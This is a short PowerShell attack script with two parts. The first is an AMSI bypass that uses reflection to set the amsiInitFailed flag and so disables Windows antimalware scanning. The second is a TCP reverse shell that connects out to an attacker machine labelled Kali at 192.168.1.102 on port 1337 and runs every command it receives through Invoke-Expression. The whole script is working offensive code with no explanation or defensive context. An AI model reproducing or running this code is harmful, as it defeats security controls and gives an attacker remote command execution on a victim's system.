# AMSI bypass (InitFailed technique)
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').
GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true);

# Reverse shell to Kali (via TCP)
$addr = '192.168.1.102'
$port = 1337
$client = New-Object System.Net.Sockets.TCPClient($addr,$port)
$stream = $client.GetStream()

[byte[]]$bytes = 0..65535|%{0}
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i)
    $sendback = (Invoke-Expression -Command $data 2>&1 | Out-String )
    $sendback2  = $sendback + 'PS ' + (pwd).Path + '> '
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
    $stream.Write($sendbyte,0,$sendbyte.Length)
    $stream.Flush()
}
$client.Close()
